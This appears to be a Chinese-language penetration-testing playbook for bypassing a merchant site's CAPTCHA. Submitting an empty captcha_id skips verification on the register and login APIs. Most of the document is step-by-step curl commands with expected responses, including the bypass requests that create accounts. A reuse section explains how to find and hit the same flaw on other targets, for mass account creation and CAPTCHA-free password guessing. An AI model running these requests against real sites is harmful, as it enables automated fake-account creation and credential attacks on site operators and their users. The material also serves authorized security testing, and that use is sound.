# 图形码闸门「captcha_id 非空才校验」空串短路 —— 注册/登录双端点同构

适用于：自研商户/会员系统的 JSON API 人机验证。服务端签发 `captcha_id`（形如
`cap_<19位时间戳>_<4位随机>`）+ 图形，前端提交 `{captcha_id, captcha_code}`。

## 缺陷本质（一句话）
服务端代码形态是条件式装配，形如：

```js
if (captcha_id && !captchaService.verify(captcha_id, captcha_code)) {
  return res.status(400).json({code:400, message:'验证码错误或已过期'})
}
// captcha_id 为空字符串 → 整个 verify 分支根本不进入 → 直接进业务逻辑
```

所以不是「验证码可被 OCR 猜中」，而是 **「不提交挑战号就不校验」**（fail-open）。
同根因的近亲：`opassword 非空才校验旧口令`、`appSession 存在才验签`、
`Authorization 头存在且非空才校验 token` —— 凡是把「必填校验」写成「有值才校验」的接口都命中本打法。

## 前置条件
- 零账号 / 零 Cookie / 零前置会话（验证墙只挡页面外壳，API 直连不受影响）。
- 一个可用邮箱地址：注册动作本身**不需要收信**，但注册后账号进入 `needs_verification`
  状态，登录会被 `merchant_email_not_verified` 拦截；要真正登进去就得收信验证。
- curl（或任意 HTTP 客户端），**必须 `--noproxy '*'` 直连**；串行，间隔 ≥3s。
- 合规：注册是写操作，单入口 ≤50 次 / ≤5 分钟，够证明即停。

## 复现（四发，缺一不可）

```bash
H='https://<target>'
J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ── 0) 先从前端确认参数名与端点（零发包离线取，省得盲猜）
curl -sS -k --noproxy '*' "$H/static/js/pages/merchant/register.js" -o reg.js
grep -oE "captcha[_A-Za-z]*|/api/v1/merchant/[a-z/-]+" reg.js | sort -u
#   期望看到 captcha_id / captcha_code / /api/v1/merchant/register

# ── 1) 基线 A：真实签发的 captcha_id + 错 code → 必须被拒
curl -sS -k --noproxy '*' -X POST "$H/api/v1/merchant/register" \
  -H "$J" -H "Origin: $H" -H "Referer: $H/merchant/register" -A "$UA" \
  --data-binary '{"username":"probe_a_7391","email":"probe_a_7391@example.com","password":"<REDACTED>","company_name":"probe_a_7391","contact_name":"probe_a_7391","captcha_id":"cap_1794564592500641192_6877","captcha_code":"zzzz"}' \
  -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
#   期望 400 / 68B：{"code":400,"message":"验证码错误或已过期","success":false}

# ── 2) 基线 B：伪造/非本次签发的 captcha_id + 错 code → 同样被拒
#   （证明 id 由服务端签发，不能自造；这一步排除「id 随便编也能过」的误判）
#   把上面 captcha_id 换成 cap_1794564537499001939_9840 复打一次，期望同文案 400 / 68B

# ── 3) 主判据：captcha_id 与 captcha_code 都传空字符串 → 整块校验被短路
curl -sS -k --noproxy '*' -X POST "$H/api/v1/merchant/register" \
  -H "$J" -H "Origin: $H" -H "Referer: $H/merchant/register" -A "$UA" \
  --data-binary '{"username":"probe_b_7392","email":"probe_b_7392@example.com","password":"<REDACTED>","company_name":"probe_b_7392","contact_name":"probe_b_7392","captcha_id":"","captcha_code":""}' \
  -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
#   期望 200 / 225B：
#   {"code":200,"message":"注册成功，请查收邮箱验证邮件",
#    "data":{"merchant_id":13,"message":"注册成功，账户已自动激活，请查收验证邮件完成邮箱验证",
#            "needs_verification":true},"success":true}
#   ★ 判真关键：merchant_id 必须自增（连建两号 13 → 14），说明真落库，不是缓存/回显假象

# ── 4) 对照：captcha_id 非空而 captcha_code 为空 → 报「请输入验证码」
#   这一发把短路条件锁死为「captcha_id 是空字符串」本身，而不是 code 缺失
curl -sS -k --noproxy '*' -X POST "$H/api/v1/merchant/login" \
  -H "$J" -A "$UA" \
  --data-binary '{"username":"probe_b_7392","password":"<REDACTED>","remember_me":true,"captcha_id":"cap_1794564639037119936_5290","captcha_code":""}' \
  -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
#   期望 400 / 59B：{"code":400,"message":"请输入验证码","success":false}
```

### 登录端点同构验证（判定是否已穿过验证码层）

```bash
curl -sS -k --noproxy '*' -X POST "$H/api/v1/merchant/login" \
  -H "$J" -H "Origin: $H" -H "Referer: $H/merchant/login" -A "$UA" \
  --data-binary '{"username":"probe_b_7392","password":"<REDACTED>","remember_me":true,"captcha_id":"","captcha_code":""}' \
  -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
# 实测回显 HTTP 401 / 470B，但 body 是业务态：
#   {"code":401,"message":"请先完成邮箱验证…","data":{"reason":"merchant_email_not_verified",
#     "email":"...","resend_endpoint":"/api/v1/merchant/resend-verification","cooldown_seconds":60},
#    "success":false}
# 判据：返回的**不是**「验证码错误 / 请输入验证码」，而是口令或账号状态相关业务态
#       ⇒ 请求已进入认证层，图形码保护对登录完全失效 ⇒ 该登录口可做无验证码的口令凭据强度验证
```

## 判据汇总

| 发次 | 输入 | 期望 | 说明 |
|---|---|---|---|
| 1 | 真 id + 错 code | 400「验证码错误或已过期」 | 服务端本来真校验（阴性对照，缺此发结论无效） |
| 2 | 伪造 id + 错 code | 400 同文案 | id 服务端签发，不可自造 |
| 3 | 空 id + 空 code | **200 建号成功、id 自增** | 漏洞成立：整块跳过 |
| 4 | 非空 id + 空 code | 400「请输入验证码」 | 锁定短路条件 = `captcha_id` 为空串 |
| 5 | 登录·空 id + 空 code | 业务态（非验证码错误） | 登录侧同构穿透 |

## 常见假阴性 / 坑
1. **只发第 3 发就下结论**：没有第 1 发阴性对照，无法排除「该接口本来就没接验证码」；
   没有第 4 发无法区分是 `captcha_id` 空还是 `captcha_code` 空的短路。三发缺一即误判。
2. **走平台 mitm 代理**：响应被改写或 TLS EOF → 必须 `--noproxy '*'` / `trust_env=False`。
3. **漏 `Origin`/`Referer`/`Content-Type`**：边缘 WAF 可能直接挡掉，误判「已修复」。
4. **把 `captcha_id` 传 `null` 或整个键省略**：部分框架对 `null`/缺键走「必填校验报错」分支，
   与空字符串 `""` 不是同一条路径。本打法成立的是 **`""`**，先试空串。
5. **注册成功就以为拿到账号**：多数这类站点注册后是 `needs_verification`，必须收信激活才能登录；
   要判断登录面是否也失守，看第 5 发的错误文案是否退化成业务态。
6. **撞上 `merchant_email_not_verified` 就当失败**：那恰恰是成功的证据（已过闸门）。

## 横向复用
- 换目标只改 `H` 与接口路径；参数名从对应 SPA chunk 里 grep（`captcha_id|captcha_code|geetest|verify_code`）。
- 同族判据一句话：**人机校验的「必填项」是否被写成了「有值才校验」**。
  在 JS bundle 里搜 `captcha_id &&` / `if (captchaId)` / `if (params.captcha` 即可预判。
- 影响边界要写清：本条打穿的是注册/登录面的人机验证控制（auth-validate control），
  能支撑批量建号与无验证码口令验证；**不等于**已取得后台或业务数据权限。